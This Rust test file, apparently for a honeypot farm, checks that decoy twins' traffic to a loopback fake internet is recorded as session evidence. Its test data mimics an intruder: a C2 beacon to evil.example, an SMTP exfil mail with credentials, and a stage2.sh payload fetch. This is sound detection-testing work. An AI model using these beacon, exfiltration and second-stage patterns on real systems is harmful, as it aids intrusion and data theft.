//! What a twin does on the network becomes evidence: a farm with the in-memory twin driver
//! and the fake internet on loopback. The test is the twin: it connects to the fake internet
//! from the address the driver says the twin has.

use crate::common;
use crate::twin::{POOL, TwinServer, pool_spec, twin_decoy, twin_server, twins_section};

use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, SocketAddr};
use std::sync::Arc;
use std::time::Duration;

use common::*;
use parking_lot::Mutex;
use rsh_base::BoxFuture;
use rsh_base::{ConnInfo, Env, SystemEnv};
use rsh_core::event::Event;
use rsh_core::fleet::{Approval, ApprovalScope, Decoy, EgressMode, FetchProxyPolicy};
use rsh_core::ports::{EventSink, PortError};
use rsh_core::{ExposureClass, Timestamp};
use rsh_fakenet::{EventContext, FakeNetEvent, FakeNetObserver, Protocol, SessionTag};
use rsh_farm::config::{FakeNetSection, NodeConfig};
use rsh_farm::events::DecoyStamp;
use rsh_farm::outbound::{Binding, Outbound, OutboundLimits, SessionIdentity};
use rsh_farm::shared::auth::HoneyAuth;
use rsh_recorder::sink::CommitOutcome;
use rsh_recorder::{
    ManifestSigner, MemorySink, NullObserver, ObjectSink, ObjectUpload, Recorder, RecorderConfig,
    Sha256Digest, StorageError,
};
use rsh_twin::{
    DriverCapabilities, MemoryDriver, ServiceEndpoint, TwinDriver, TwinError, TwinHealth, TwinId,
    TwinNetworkIdentity, TwinSpec,
};
use serde_json::Value;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream, UdpSocket};

const V4: IpAddr = IpAddr::V4(Ipv4Addr::LOCALHOST);
const V6: IpAddr = IpAddr::V6(Ipv6Addr::LOCALHOST);
/// A public address the stub proxy answers for; nothing is ever sent to it.
const UPSTREAM: &str = "93.184.216.34";
const PAYLOAD: &[u8] = b"#!/bin/sh\necho second-stage-9c1f\n";

/// The memory driver, saying under which address the fake internet sees each twin, in the
/// order the twins are handed to sessions.
struct Addressed {
    inner: MemoryDriver,
    free: Mutex<Vec<IpAddr>>,
    given: Mutex<Vec<(TwinId, IpAddr)>>,
}

impl Addressed {
    fn new(target: SocketAddr, addresses: &[IpAddr]) -> Arc<Self> {
        let inner = MemoryDriver::new();
        inner.set_service_target("http", target);
        let mut free = addresses.to_vec();
        free.reverse();
        Arc::new(Self {
            inner,
            free: Mutex::new(free),
            given: Mutex::default(),
        })
    }
}

impl TwinDriver for Addressed {
    fn name(&self) -> &'static str {
        self.inner.name()
    }
    fn capabilities(&self, spec: &TwinSpec) -> DriverCapabilities {
        self.inner.capabilities(spec)
    }
    fn prepare<'a>(
        &'a self,
        id: &'a TwinId,
        spec: &'a TwinSpec,
    ) -> BoxFuture<'a, Result<(), TwinError>> {
        self.inner.prepare(id, spec)
    }
    fn start<'a>(&'a self, id: &'a TwinId) -> BoxFuture<'a, Result<(), TwinError>> {
        self.inner.start(id)
    }
    fn health<'a>(&'a self, id: &'a TwinId) -> BoxFuture<'a, Result<TwinHealth, TwinError>> {
        self.inner.health(id)
    }
    fn endpoints<'a>(
        &'a self,
        id: &'a TwinId,
    ) -> BoxFuture<'a, Result<Vec<ServiceEndpoint>, TwinError>> {
        self.inner.endpoints(id)
    }
    fn pause<'a>(&'a self, id: &'a TwinId) -> BoxFuture<'a, Result<(), TwinError>> {
        self.inner.pause(id)
    }
    fn resume<'a>(&'a self, id: &'a TwinId) -> BoxFuture<'a, Result<(), TwinError>> {
        self.inner.resume(id)
    }
    fn destroy<'a>(&'a self, id: &'a TwinId) -> BoxFuture<'a, Result<(), TwinError>> {
        self.inner.destroy(id)
    }
    fn sweep(&self) -> BoxFuture<'_, Result<usize, TwinError>> {
        self.inner.sweep()
    }
    fn network_identity<'a>(
        &'a self,
        id: &'a TwinId,
    ) -> BoxFuture<'a, Option<TwinNetworkIdentity>> {
        let mut given = self.given.lock();
        let ip = match given.iter().find(|(i, _)| i == id) {
            Some((_, ip)) => Some(*ip),
            None => {
                let ip = self.free.lock().pop();
                if let Some(ip) = ip {
                    given.push((id.clone(), ip));
                }
                ip
            }
        };
        let identity = ip.map(|ip| TwinNetworkIdentity {
            source_addresses: vec![ip],
            ..TwinNetworkIdentity::default()
        });
        Box::pin(async move { identity })
    }
}

/// A `CONNECT` proxy that serves [`PAYLOAD`] itself, whatever it is asked for.
async fn stub_proxy() -> SocketAddr {
    let listener = TcpListener::bind((V4, 0))
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    let addr = listener.local_addr().unwrap_or_else(|e| panic!("{e}"));
    tokio::spawn(async move {
        while let Ok((mut s, _)) = listener.accept().await {
            tokio::spawn(async move {
                let connect = read_head(&mut s).await;
                if !connect.starts_with(b"CONNECT ") {
                    return;
                }
                let _ = s
                    .write_all(b"HTTP/1.1 200 Connection established\r\n\r\n")
                    .await;
                read_head(&mut s).await;
                let head = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/x-sh\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    PAYLOAD.len()
                );
                let _ = s.write_all(head.as_bytes()).await;
                let _ = s.write_all(PAYLOAD).await;
                let _ = s.shutdown().await;
            });
        }
    });
    addr
}

/// Reads up to the blank line.
async fn read_head(s: &mut TcpStream) -> Vec<u8> {
    let mut buf = Vec::new();
    let mut byte = [0u8; 1];
    while !buf.ends_with(b"\r\n\r\n") && buf.len() < 16 * 1024 {
        match s.read(&mut byte).await {
            Ok(1) => buf.push(byte[0]),
            _ => break,
        }
    }
    buf
}

pub(crate) fn fakenet(proxy: Option<SocketAddr>) -> FakeNetSection {
    let proxy = proxy.map(|p| {
        serde_json::json!({ "mode": "connect_proxy", "address": p.to_string(), "resolve": "proxy" })
    });
    let listener = |ip: IpAddr| serde_json::json!({ "address": ip.to_string(), "ports": ["0"] });
    let mut config = serde_json::json!({
        "listen": {
            "dns_udp": [SocketAddr::new(V4, 0).to_string(), SocketAddr::new(V6, 0).to_string()],
            "tcp": [listener(V4), listener(V6)],
        },
        "dns": { "sink": { "mode": "fixed", "v4": ["10.66.0.1"] } },
        "tcp": { "sniff_timeout_ms": 300 },
        "limits": { "idle_timeout_ms": 20_000, "shutdown_grace_ms": 500 },
        "fetch": {
            "enabled": true,
            "decoys": "all",
            "sessions": "all",
            "rate_per_minute": 600,
            "burst": 50,
        },
    });
    if let Some(p) = proxy {
        config["fetch_upstream"] = p;
    }
    FakeNetSection {
        config: serde_json::from_value(config).unwrap_or_else(|e| panic!("fakenet: {e}")),
        probe_timeout_ms: 1_000,
    }
}

/// A farm whose twins reach the fake internet and may have payloads fetched.
struct Rig {
    farm: Farm,
    udp: Vec<SocketAddr>,
    tcp: Vec<SocketAddr>,
}

struct Setup {
    limits: OutboundLimits,
    addresses: Vec<IpAddr>,
    proxy: Option<SocketAddr>,
    sink: Option<Arc<dyn ObjectSink>>,
}

impl Default for Setup {
    fn default() -> Self {
        Self {
            limits: OutboundLimits::default(),
            addresses: vec![V4, V6],
            proxy: None,
            sink: None,
        }
    }
}

async fn rig(twin: &TwinServer, setup: Setup) -> Rig {
    let mut section = twins_section(twin.addr);
    section.node_rules.truncate(1);
    let driver = Addressed::new(twin.addr, &setup.addresses);
    let (limits, net) = (setup.limits, fakenet(setup.proxy));
    let farm = Farm::start(FarmOpts {
        configure: Some(Box::new(move |c: &mut NodeConfig, _| {
            c.twins = Some(section);
            c.fakenet = Some(net);
            c.outbound = limits;
        })),
        twin_pools: vec![pool_spec()],
        decoys_from: Some(Box::new(|f: &Fleet| {
            let mut d: Decoy = twin_decoy(f);
            // Two sessions at once, each with its own twin.
            d.twin_policy.max_concurrent = 2;
            d.egress.mode = EgressMode::FakeInternet;
            d.egress.fetch_proxy = Some(FetchProxyPolicy {
                max_bytes: 1 << 20,
                max_fetches_per_session: 16,
                schemes: vec!["http".into()],
            });
            // Loosened egress needs two approvers of its own.
            d.approvals.extend(["first", "second"].map(|who| Approval {
                approver: who.into(),
                scope: ApprovalScope::Egress,
                at: Timestamp::now(&SystemEnv::new()),
                comment: None,
            }));
            vec![d]
        })),
        twin_driver: Some(driver),
        object_sink: setup.sink,
        ..FarmOpts::default()
    })
    .await;
    let bound = farm
        .node()
        .twins()
        .unwrap_or_else(|| panic!("no twins"))
        .fakenet_addrs()
        .await
        .unwrap_or_else(|| panic!("no fake internet"));
    Rig {
        farm,
        udp: bound.dns_udp,
        tcp: bound.tcp,
    }
}

/// An attacker whose session has a twin: the decoy connection is returned open.
async fn session(rig: &Rig) -> TcpStream {
    let manager = rig
        .farm
        .node()
        .twins()
        .cloned()
        .unwrap_or_else(|| panic!("no twins"));
    eventually("a warm twin", || {
        manager.metrics().kinds.values().any(|k| k.warm >= 1)
    })
    .await;
    let mut s = TcpStream::connect(rig.farm.http_addr())
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    s.write_all(&get_request("/api/nope"))
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    let r = read_response(&mut s).await;
    assert!(
        r.ends_with(b"twin:/api/nope"),
        "{}",
        String::from_utf8_lossy(&r)
    );
    s
}

/// A DNS A query for `name`; the answer's bytes.
pub(crate) async fn dns(server: SocketAddr, name: &str) -> Vec<u8> {
    let socket = UdpSocket::bind(SocketAddr::new(server.ip(), 0))
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    let mut q = vec![0x12, 0x34, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0];
    for label in name.split('.') {
        q.push(u8::try_from(label.len()).unwrap_or(0));
        q.extend_from_slice(label.as_bytes());
    }
    q.extend_from_slice(&[0, 0, 1, 0, 1]);
    socket
        .send_to(&q, server)
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    let mut buf = vec![0u8; 512];
    let (n, _) = tokio::time::timeout(Duration::from_secs(5), socket.recv_from(&mut buf))
        .await
        .unwrap_or_else(|_| panic!("no DNS answer"))
        .unwrap_or_else(|e| panic!("{e}"));
    buf.truncate(n);
    buf
}

/// Sends `bytes` to the fake internet and reads until it closes or `until` is seen.
async fn talk(server: SocketAddr, bytes: &[u8], until: &[u8]) -> Vec<u8> {
    let mut s = TcpStream::connect(server)
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    s.write_all(bytes).await.unwrap_or_else(|e| panic!("{e}"));
    read_until(&mut s, until).await
}

async fn read_until(s: &mut TcpStream, until: &[u8]) -> Vec<u8> {
    let mut got = Vec::new();
    let mut chunk = [0u8; 1024];
    let read = async {
        while until.is_empty() || !got.windows(until.len()).any(|w| w == until) {
            match s.read(&mut chunk).await {
                Ok(0) | Err(_) => break,
                Ok(n) => got.extend_from_slice(&chunk[..n]),
            }
        }
    };
    let _ = tokio::time::timeout(Duration::from_secs(5), read).await;
    got
}

fn str_at<'a>(e: &'a Value, p: &str) -> Option<&'a str> {
    e.pointer(p).and_then(Value::as_str)
}

/// The events about twins' traffic: those carrying the attribution.
fn traffic(events: &[Value]) -> Vec<&Value> {
    events
        .iter()
        .filter(|e| e.pointer("/rshoney/outbound/attribution").is_some())
        .collect()
}

pub(crate) fn action<'a>(events: &'a [Value], name: &str) -> Vec<&'a Value> {
    events
        .iter()
        .filter(|e| str_at(e, "/event/action") == Some(name))
        .collect()
}

/// The session ids of the open events, in order.
pub(crate) fn opened(events: &[Value]) -> Vec<String> {
    events
        .iter()
        .filter(|e| {
            dataset(e) == "rshoney.connection"
                && str_at(e, "/rshoney/connection/phase") == Some("open")
        })
        .map(|e| session_of(e).to_owned())
        .collect()
}

fn sha256(bytes: &[u8]) -> String {
    Sha256Digest::of(bytes).to_hex()
}

/// The manifest a `twin-recording` or close event names, as JSON.
fn manifest(farm: &Farm, event: &Value) -> Value {
    let digest = str_at(event, "/rshoney/capture/manifest_sha256")
        .unwrap_or_else(|| panic!("no manifest in {event}"));
    let bytes = farm
        .object(digest)
        .unwrap_or_else(|| panic!("manifest not stored"));
    serde_json::from_slice(&bytes).unwrap_or_else(|e| panic!("{e}"))
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn what_a_twin_does_is_evidence_of_its_session() {
    let twin = twin_server().await;
    let proxy = stub_proxy().await;
    let mut farm_rig = rig(
        &twin,
        Setup {
            proxy: Some(proxy),
            ..Setup::default()
        },
    )
    .await;
    let attacker = session(&farm_rig).await;
    let (udp, tcp) = (farm_rig.udp[0], farm_rig.tcp[0]);

    // DNS.
    let answer = dns(udp, "evil.example").await;
    assert!(answer.len() > 12, "{answer:?}");
    // HTTP, with a token of the intruder's own.
    let r = talk(
        tcp,
        b"GET /c2/beacon?token=their-own-c2-token HTTP/1.1\r\nHost: evil.example\r\nUser-Agent: implant/1.0\r\nX-Loot: correct-horse\r\nConnection: close\r\n\r\n",
        b"\r\n\r\n",
    )
    .await;
    assert!(
        r.starts_with(b"HTTP/1.1"),
        "{}",
        String::from_utf8_lossy(&r)
    );
    // A raw stream.
    talk(tcp, b"\x00\x01raw-c2-hello", b"nothing-comes-back").await;
    // A mail with a password.
    let mut smtp = TcpStream::connect(tcp)
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    for (send, expect) in [
        ("EHLO bot\r\n", "250 "),
        // base64 of "\0bot\0their-smtp-password"
        ("AUTH PLAIN AGJvdAB0aGVpci1zbXRwLXBhc3N3b3Jk\r\n", "235"),
        ("MAIL FROM:<bot@evil.example>\r\n", "250"),
        ("RCPT TO:<victim@corp.example>\r\n", "250"),
        ("DATA\r\n", "354"),
        ("Subject: exfil\r\n\r\nstolen-rows-77\r\n.\r\n", "250"),
        ("QUIT\r\n", "221"),
    ] {
        smtp.write_all(send.as_bytes())
            .await
            .unwrap_or_else(|e| panic!("{e}"));
        let r = read_until(&mut smtp, expect.as_bytes()).await;
        assert!(
            String::from_utf8_lossy(&r).contains(expect),
            "{send:?} -> {}",
            String::from_utf8_lossy(&r)
        );
    }
    drop(smtp);
    // TLS.
    drop(tls_connect(tcp, &[b"http/1.1"]).await);
    // A second stage.
    let r = talk(
        tcp,
        format!("GET http://{UPSTREAM}/stage2.sh HTTP/1.1\r\nHost: {UPSTREAM}\r\nConnection: close\r\n\r\n")
            .as_bytes(),
        PAYLOAD,
    )
    .await;
    assert!(
        r.ends_with(PAYLOAD),
        "not fetched: {}",
        String::from_utf8_lossy(&r)
    );

    let events = farm_rig
        .farm
        .wait_for("every kind of twin traffic", |v| {
            let datasets: Vec<&str> = traffic(v).iter().map(|e| dataset(e)).collect();
            [
                "rshoney.outbound",
                "rshoney.credential",
                "rshoney.tls",
                "rshoney.file",
            ]
            .iter()
            .all(|d| datasets.contains(d))
                && action(v, "twin-fetch")
                    .iter()
                    .any(|e| str_at(e, "/rshoney/outbound/verdict") == Some("fetched"))
                && action(v, "twin-file")
                    .iter()
                    .any(|e| str_at(e, "/rshoney/artifact/origin") == Some("fetch"))
                && action(v, "twin-file")
                    .iter()
                    .any(|e| str_at(e, "/rshoney/artifact/via") == Some("smtp"))
        })
        .await;
    assert_events_valid(&events);
    // A persona account's password is redacted in these events as in any other; what is
    // the intruder's own is kept (below).
    let published = serde_json::to_string(&events).unwrap_or_else(|e| panic!("{e}"));
    assert!(!published.contains("correct-horse"), "{published}");
    assert!(published.contains("X-Loot"), "{published}");
    let session_id = opened(&events)
        .first()
        .cloned()
        .unwrap_or_else(|| panic!("no session"));
    // Everything is this session's, decoy, actor and twin; the probes left no trace.
    for e in traffic(&events) {
        assert_eq!(
            str_at(e, "/rshoney/outbound/attribution"),
            Some("session"),
            "{e}"
        );
        assert_eq!(session_of(e), session_id, "{e}");
        assert!(str_at(e, "/rshoney/decoy/id").is_some(), "{e}");
        assert!(str_at(e, "/rshoney/actor/key").is_some(), "{e}");
        assert!(str_at(e, "/rshoney/outbound/twin_id").is_some(), "{e}");
        assert_eq!(str_at(e, "/rshoney/outbound/farm_node"), Some(NODE), "{e}");
    }
    // Outbound events have the twin as their source, with no `source.ip`.
    for e in traffic(&events)
        .iter()
        .filter(|e| dataset(e) != "rshoney.file")
    {
        assert_eq!(str_at(e, "/network/direction"), Some("outbound"), "{e}");
        assert_eq!(str_at(e, "/source/address"), Some("127.0.0.1"), "{e}");
        assert!(e.pointer("/source/ip").is_none(), "{e}");
        assert!(
            e.pointer("/destination/ip").is_none(),
            "a sinkhole or loopback address is not evidence: {e}"
        );
        assert_eq!(str_at(e, "/destination/address"), Some("127.0.0.1"), "{e}");
    }

    let dns_event = action(&events, "twin-dns");
    let dns_event = dns_event.first().unwrap_or_else(|| panic!("no DNS event"));
    assert_eq!(
        str_at(dns_event, "/dns/question/name"),
        Some("evil.example")
    );
    assert_eq!(str_at(dns_event, "/dns/response_code"), Some("NOERROR"));
    assert_eq!(str_at(dns_event, "/dns/resolved_ip/0"), Some("10.66.0.1"));

    let requests = action(&events, "twin-http-request");
    let beacon = requests
        .iter()
        .find(|e| str_at(e, "/url/path") == Some("/c2/beacon"))
        .unwrap_or_else(|| panic!("no beacon: {requests:?}"));
    assert_eq!(str_at(beacon, "/url/domain"), Some("evil.example"));
    assert_eq!(
        str_at(beacon, "/url/query"),
        Some("token=their-own-c2-token")
    );
    assert_eq!(str_at(beacon, "/http/request/method"), Some("GET"));
    assert_eq!(str_at(beacon, "/user_agent/original"), Some("implant/1.0"));
    assert_eq!(
        str_at(beacon, "/rshoney/http/request_headers/0/name"),
        Some("Host")
    );
    let head = str_at(beacon, "/rshoney/outbound/request_head/sha256")
        .unwrap_or_else(|| panic!("no request head: {beacon}"));
    assert!(
        farm_rig
            .farm
            .object(head)
            .is_some_and(|b| b.starts_with(b"GET /c2/beacon")),
    );

    let credential = events
        .iter()
        .find(|e| dataset(e) == "rshoney.credential" && e.pointer("/rshoney/outbound").is_some())
        .unwrap_or_else(|| panic!("no credential"));
    assert_eq!(str_at(credential, "/user/name"), Some("bot"));
    assert_eq!(
        str_at(credential, "/rshoney/credential/secret/value/password"),
        Some("their-smtp-password"),
        "{credential}"
    );

    let hello = action(&events, "twin-tls-client-hello");
    let hello = hello.first().unwrap_or_else(|| panic!("no client hello"));
    assert!(str_at(hello, "/tls/client/ja3").is_some(), "{hello}");
    assert!(str_at(hello, "/tls/client/ja4").is_some(), "{hello}");
    assert!(
        str_at(hello, "/rshoney/tls/client_hello/sha256").is_some(),
        "{hello}"
    );

    // A URL with a query is not retrieved (the fake internet's policy), and that is said.
    let fetches = action(&events, "twin-fetch");
    assert!(
        fetches
            .iter()
            .any(|e| str_at(e, "/url/path") == Some("/c2/beacon")
                && str_at(e, "/rshoney/outbound/verdict") == Some("denied")),
        "{fetches:?}"
    );
    let fetch = fetches
        .iter()
        .find(|e| str_at(e, "/rshoney/outbound/verdict") == Some("fetched"))
        .unwrap_or_else(|| panic!("no fetch"));
    assert_eq!(str_at(fetch, "/url/domain"), Some(UPSTREAM));
    assert_eq!(
        str_at(fetch, "/rshoney/outbound/sha256"),
        Some(sha256(PAYLOAD).as_str())
    );

    let files = action(&events, "twin-file");
    let fetched = files
        .iter()
        .find(|e| str_at(e, "/rshoney/artifact/origin") == Some("fetch"))
        .unwrap_or_else(|| panic!("no fetched file"));
    assert_eq!(
        str_at(fetched, "/rshoney/artifact/source_url"),
        Some(format!("http://{UPSTREAM}/stage2.sh").as_str())
    );
    assert_eq!(str_at(fetched, "/file/name"), Some("stage2.sh"));
    assert_eq!(str_at(fetched, "/file/mime_type"), Some("application/x-sh"));
    assert_eq!(
        str_at(fetched, "/file/hash/sha256"),
        Some(sha256(PAYLOAD).as_str())
    );
    assert_eq!(
        farm_rig.farm.object(&sha256(PAYLOAD)).as_deref(),
        Some(PAYLOAD)
    );
    let mail = files
        .iter()
        .find(|e| str_at(e, "/rshoney/artifact/via") == Some("smtp"))
        .unwrap_or_else(|| panic!("no mail"));
    assert_eq!(
        str_at(mail, "/email/from/address/0"),
        Some("bot@evil.example")
    );
    let message = str_at(mail, "/rshoney/artifact/object/sha256")
        .and_then(|d| farm_rig.farm.object(d))
        .unwrap_or_else(|| panic!("mail not stored"));
    assert!(
        message.windows(14).any(|w| w == b"stolen-rows-77"),
        "{}",
        String::from_utf8_lossy(&message)
    );
    let stream = files
        .iter()
        .find(|e| str_at(e, "/rshoney/artifact/via") == Some("generic"))
        .unwrap_or_else(|| panic!("no stream capture: {files:?}"));
    assert!(str_at(stream, "/rshoney/artifact/object/sha256").is_some());

    // The session's recording lists what its twin's traffic left.
    drop(attacker);
    let events = farm_rig
        .farm
        .wait_for("the close", |v| {
            summaries(v).iter().any(|s| session_of(s) == session_id)
        })
        .await;
    let close = summaries(&events)
        .into_iter()
        .find(|s| session_of(s) == session_id)
        .unwrap_or_else(|| panic!("no close"));
    let listed = manifest(&farm_rig.farm, close).to_string();
    assert!(listed.contains(&sha256(PAYLOAD)), "{listed}");
    assert!(action(&events, "twin-recording").is_empty());
    farm_rig.farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_twins_are_never_mixed_and_a_stranger_is_marked() {
    let twin = twin_server().await;
    let mut rig = rig(
        &twin,
        Setup {
            limits: OutboundLimits {
                late_quiet_ms: 300,
                ..OutboundLimits::default()
            },
            ..Setup::default()
        },
    )
    .await;
    // Before any session: nobody.
    dns(rig.udp[0], "early.example").await;
    let early = rig
        .farm
        .wait_for("the early query", |v| !action(v, "twin-dns").is_empty())
        .await;
    let e = action(&early, "twin-dns")[0];
    assert_eq!(
        str_at(e, "/rshoney/outbound/attribution"),
        Some("unattributed")
    );
    assert!(e.pointer("/rshoney/session").is_none(), "{e}");
    assert!(e.pointer("/rshoney/decoy").is_none(), "{e}");
    assert!(e.pointer("/rshoney/actor").is_none(), "{e}");
    assert_eq!(str_at(e, "/source/address"), Some("127.0.0.1"));

    // What a stranger sends is kept too, in a recording that names nobody.
    talk(rig.tcp[0], b"\x00\x04stranger-stream", b"no-answer").await;
    let events = rig
        .farm
        .wait_for("the unattributed recording", |v| {
            !action(v, "twin-recording").is_empty()
        })
        .await;
    assert_events_valid(&events);
    let announced = action(&events, "twin-recording")[0];
    assert_eq!(
        str_at(announced, "/rshoney/outbound/attribution"),
        Some("unattributed")
    );
    assert!(
        str_at(announced, "/rshoney/session/id").is_some(),
        "{announced}"
    );
    for absent in ["/rshoney/decoy", "/rshoney/actor", "/source/ip"] {
        assert!(announced.pointer(absent).is_none(), "{announced}");
    }
    let file = action(&events, "twin-file");
    let digest = str_at(file[0], "/rshoney/artifact/object/sha256")
        .unwrap_or_else(|| panic!("no object: {file:?}"));
    assert!(manifest(&rig.farm, announced).to_string().contains(digest));

    let first = session(&rig).await;
    let second = session(&rig).await;
    let (v4, v6) = (rig.udp[0], rig.udp[1]);
    dns(v4, "from-first.example").await;
    dns(v6, "from-second.example").await;
    let events = rig
        .farm
        .wait_for("both queries", |v| action(v, "twin-dns").len() >= 3)
        .await;
    assert_events_valid(&events);
    let ids = opened(&events);
    assert_eq!(ids.len(), 2, "{ids:?}");
    let named = |name: &str| {
        action(&events, "twin-dns")
            .into_iter()
            .find(|e| str_at(e, "/dns/question/name") == Some(name))
            .unwrap_or_else(|| panic!("no {name}"))
    };
    let a = named("from-first.example");
    let b = named("from-second.example");
    assert_eq!(session_of(a), ids[0]);
    assert_eq!(session_of(b), ids[1]);
    assert_eq!(str_at(b, "/source/address"), Some("::1"));
    assert_ne!(
        str_at(a, "/rshoney/outbound/twin_id"),
        str_at(b, "/rshoney/outbound/twin_id")
    );
    drop((first, second));
    rig.farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn what_arrives_after_the_session_is_marked_and_recorded_apart() {
    let twin = twin_server().await;
    let mut rig = rig(
        &twin,
        Setup {
            limits: OutboundLimits {
                late_quiet_ms: 300,
                ..OutboundLimits::default()
            },
            ..Setup::default()
        },
    )
    .await;
    let attacker = session(&rig).await;
    // A connection the twin opens while the session runs and keeps after it.
    let mut beacon = TcpStream::connect(rig.tcp[0])
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    beacon
        .write_all(b"\x00\x02still-here-")
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    drop(attacker);
    let events = rig.farm.wait_summaries(1).await;
    let session_id = opened(&events)[0].clone();
    beacon
        .write_all(b"after-the-session")
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    drop(beacon);
    let events = rig
        .farm
        .wait_for("the late recording", |v| {
            !action(v, "twin-recording").is_empty()
        })
        .await;
    assert_events_valid(&events);
    let close = summaries(&events)[0];
    let late = action(&events, "twin-file");
    let late = late.first().unwrap_or_else(|| panic!("no late file"));
    assert_eq!(
        str_at(late, "/rshoney/outbound/attribution"),
        Some("after_session")
    );
    assert_eq!(
        str_at(late, "/rshoney/outbound/last_session_id"),
        Some(session_id.as_str())
    );
    assert!(late.pointer("/rshoney/session").is_none(), "{late}");
    assert!(str_at(late, "/rshoney/actor/key").is_some(), "{late}");

    // The recording made after the session is announced under it, so that it expires with
    // it, and leaves the session's own recording as it was.
    let announced = action(&events, "twin-recording")[0];
    assert_eq!(session_of(announced), session_id);
    assert_eq!(str_at(announced, "/source/ip"), Some("127.0.0.1"));
    assert_eq!(
        announced.pointer("/rshoney/capture/marks_reoffers"),
        Some(&Value::Bool(true))
    );
    assert_ne!(
        str_at(announced, "/rshoney/capture/manifest_sha256"),
        str_at(close, "/rshoney/capture/manifest_sha256")
    );
    let digest = str_at(late, "/rshoney/artifact/object/sha256")
        .unwrap_or_else(|| panic!("no object: {late}"));
    assert!(
        manifest(&rig.farm, announced).to_string().contains(digest),
        "the late recording lists the stream"
    );
    assert!(
        rig.farm
            .object(digest)
            .is_some_and(|b| b.ends_with(b"after-the-session")),
    );
    rig.farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_flood_stays_within_its_bounds_and_is_counted() {
    let twin = twin_server().await;
    let mut rig = rig(
        &twin,
        Setup {
            limits: OutboundLimits {
                window_ms: 1_500,
                events_per_window: 5,
                ..OutboundLimits::default()
            },
            ..Setup::default()
        },
    )
    .await;
    let attacker = session(&rig).await;
    for i in 0..60 {
        dns(rig.udp[0], &format!("q{i}.flood.example")).await;
    }
    let summarised = |v: &[Value]| -> u64 {
        action(v, "twin-aggregate")
            .iter()
            .filter_map(|e| e.pointer("/rshoney/anomaly/aggregate/suppressed")?.as_u64())
            .sum()
    };
    let events = rig
        .farm
        .wait_for("every query counted", |v| {
            action(v, "twin-dns").len() as u64 + summarised(v) >= 60
        })
        .await;
    assert_events_valid(&events);
    let written = action(&events, "twin-dns").len() as u64;
    assert_eq!(written + summarised(&events), 60, "nothing counted twice");
    // The queries are over within a few windows at the most.
    let windows = action(&events, "twin-aggregate").len() as u64 + 1;
    assert!(
        written <= 5 * windows,
        "{written} written in {windows} windows"
    );
    assert!(summarised(&events) > 0);
    let summary = action(&events, "twin-aggregate")[0];
    assert_eq!(
        str_at(summary, "/rshoney/anomaly/code"),
        Some("twin_traffic_summarised")
    );
    assert_eq!(
        str_at(summary, "/rshoney/outbound/attribution"),
        Some("session")
    );
    let destination = str_at(
        summary,
        "/rshoney/anomaly/aggregate/destinations/0/destination",
    )
    .unwrap_or_else(|| panic!("{summary}"));
    assert!(destination.starts_with("dns "), "{destination}");
    let metrics = rig.farm.node().metrics_text();
    assert_eq!(
        metric_value(&metrics, "twin_events_summarised"),
        summarised(&events)
    );
    drop(attacker);
    rig.farm.stop().await;
}

/// Refuses any object that holds `MARK`; stores the others.
struct Refusing(Arc<MemorySink>);

const MARK: &[u8] = b"refuse-this-object";

struct Checked(Box<dyn ObjectUpload>);

impl ObjectUpload for Checked {
    fn write<'a>(&'a mut self, chunk: &'a [u8]) -> BoxFuture<'a, Result<(), StorageError>> {
        if chunk.windows(MARK.len()).any(|w| w == MARK) {
            return Box::pin(async {
                Err(StorageError::Backend("refused by the test store".into()))
            });
        }
        self.0.write(chunk)
    }
    fn commit(
        self: Box<Self>,
        digest: Sha256Digest,
        size: u64,
    ) -> BoxFuture<'static, Result<CommitOutcome, StorageError>> {
        self.0.commit(digest, size)
    }
    fn abort(self: Box<Self>) -> BoxFuture<'static, ()> {
        self.0.abort()
    }
}

impl ObjectSink for Refusing {
    fn begin<'a>(
        &'a self,
        media_type: &'a str,
    ) -> BoxFuture<'a, Result<Box<dyn ObjectUpload>, StorageError>> {
        Box::pin(async move {
            let inner = self.0.begin(media_type).await?;
            Ok(Box::new(Checked(inner)) as Box<dyn ObjectUpload>)
        })
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_store_failure_is_reported() {
    let twin = twin_server().await;
    let sink: Arc<dyn ObjectSink> = Arc::new(Refusing(Arc::new(MemorySink::new())));
    let mut rig = rig(
        &twin,
        Setup {
            sink: Some(sink),
            ..Setup::default()
        },
    )
    .await;
    let attacker = session(&rig).await;
    talk(rig.tcp[0], b"\x00\x03refuse-this-object", b"no-answer").await;
    let events = rig
        .farm
        .wait_for("the failure", |v| {
            traffic(v)
                .iter()
                .any(|e| str_at(e, "/rshoney/anomaly/code") == Some("artifact_store_failed"))
        })
        .await;
    assert_events_valid(&events);
    let failed = traffic(&events)
        .into_iter()
        .find(|e| str_at(e, "/rshoney/anomaly/code") == Some("artifact_store_failed"))
        .unwrap_or_else(|| panic!("no anomaly"));
    assert_eq!(
        str_at(failed, "/rshoney/outbound/attribution"),
        Some("session")
    );
    // The record of a twin that cannot be kept closes the gate, as any recording does.
    let manager = rig
        .farm
        .node()
        .twins()
        .cloned()
        .unwrap_or_else(|| panic!("no twins"));
    assert!(!manager.gate().is_open(), "{POOL} still open");
    drop(attacker);
    rig.farm.stop().await;
}

#[derive(Default)]
struct Captured(Mutex<Vec<Value>>);

impl EventSink for Captured {
    fn publish<'a>(&'a self, event: &'a Event) -> BoxFuture<'a, Result<(), PortError>> {
        let value = serde_json::to_value(event).unwrap_or_else(|e| panic!("{e}"));
        self.0.lock().push(value);
        Box::pin(async { Ok(()) })
    }
}

